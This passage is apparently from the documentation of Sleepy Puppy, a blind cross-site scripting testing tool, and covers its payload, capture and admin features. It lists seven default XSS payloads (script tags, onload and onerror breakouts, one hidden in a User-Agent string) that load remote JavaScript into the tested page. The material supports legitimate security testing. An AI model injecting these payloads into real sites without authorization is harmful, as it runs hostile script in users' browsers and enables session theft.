#Models
This section describes the models within Sleepy Puppy and how they interact together.  For an end-to-end example on using Sleepy Puppy, see the Tutorial section.

## Payloads
Payloads are where you specify what and how you are testing the application. You provide some simple metadata as well as a placeholder where the application will automatically inject the JavaScript payload used to track the capture.

###Viewing Payloads

![Payload View](http://i.snag.gy/f6sbb.jpg)

The Payload view is a collection of all of the Paylods you have created for testing blind cross-site scripting. Payloads that have Captures will have a "Yes" in the Captured column.

###Creating Payloads

![Payload](http://i.snag.gy/YKch9.jpg)

When creating payloads, provide the Payload string. Use the $1 placeholder for the payload so Sleepy Puppy can automatically build you out a custom JavaScript file.  The rest of the fields are optional.

Next, copy the Payload from the Payload View and inject it in the application you are testing.  

###Default Payloads
In order to get you started, Sleepy Puppy has a set of default Payloads you can use for testing.  If you followed the Setup guide, your application will already have them.  They are enumerated below:

```
'<script src=$1></script>'
'</script><script src=$1>'
'&lt;script src=$1&gt;&lt;/script&gt;
'&lt;/script&gt;&lt;script src=$1&gt;'
'" onload="var s=document.createElement('script');s.src='$1';document.getElementsByTagName('head')[0].appendChild(s);" garbage="'
"""'"><img src=x onerror="var s=document.createElement('script');s.src='$1';document.getElementsByTagName('head')[0].appendChild(s);">"""
"""Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2228.0 Safari/537.36 '"><img src=x onerror="var s=document.createElement('script');s.src='$1';document.getElementsByTagName('head')[0].appendChild(s);">"""
```

## Admin

Admin is where you can setup how user access to sleepy puppy. All users who are a member of the Admin model have the same permissions.

### Admin View
The Admin view lists the members who have access to sleepy puppy. In addition, an API key is generated that must be used to access the API.

![Admin View](http://i.snag.gy/vBtoN.jpg)

### Create an Admin Account

There are two ways to create an admin account. The first is via command line:

`python manage.py create_login`

The second is via the Admin page (once you are authenticated):

![new admin](http://i.snag.gy/t7cvX.jpg)

##Users